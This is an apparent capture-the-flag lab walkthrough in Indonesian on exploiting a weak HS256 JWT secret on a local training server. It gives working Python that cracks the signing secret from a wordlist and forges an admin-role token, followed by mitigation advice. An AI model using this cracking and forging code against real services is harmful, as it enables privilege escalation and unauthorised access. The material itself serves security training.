# Walkthrough — JWT HS256 Secret Lemah

1. Start lab: `BASE=http://127.0.0.1:<port>`.

2. Login:

   ```bash
   TOKEN=$(curl -s -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
     -d '{"username":"siswa","password":"siswa123"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
   echo "$TOKEN"
   ```

3. Crack secret secara offline:

   ```python
   import base64, hashlib, hmac, json
   token = open("token.txt").read().strip()  # simpan $TOKEN ke token.txt
   h, p, s = token.split(".")
   def b64d(x): return base64.urlsafe_b64decode(x + "=" * (-len(x) % 4))
   print(json.loads(b64d(h)), json.loads(b64d(p)))
   for word in open("wordlist.txt").read().splitlines():
       sig = base64.urlsafe_b64encode(
           hmac.new(word.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
       ).rstrip(b"=").decode()
       if hmac.compare_digest(sig, s):
           print("SECRET:", word); break
   ```

   Secret yang cocok: `s3kolah2026`.

4. Buat token admin:

   ```python
   import base64, hashlib, hmac, json, time
   secret = "s3kolah2026"
   def b64e(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
   header = b64e(json.dumps({"alg":"HS256","typ":"JWT"}, separators=(",",":")).encode())
   payload = b64e(json.dumps({"sub":"siswa","role":"admin","iat":int(time.time()),"exp":int(time.time())+3600}, separators=(",",":")).encode())
   sig = b64e(hmac.new(secret.encode(), f"{header}.{payload}".encode(), hashlib.sha256).digest())
   print(f"{header}.{payload}.{sig}")
   ```

5. Akses endpoint admin:

   ```bash
   curl -s "$BASE/api/admin" -H "Authorization: Bearer <token_admin>"
   ```

   Respons berisi `{"admin": true, "flag": "LKS{...}"}`. Submit flag.

# Mitigasi

- Gunakan secret acak 32+ byte (mis. `secrets.token_urlsafe(48)`) dari secret manager.
- Utamakan RS256/EdDSA dengan manajemen kunci yang baik.
- Batasi masa berlaku token dan tolak token dengan `alg` tak terduga.
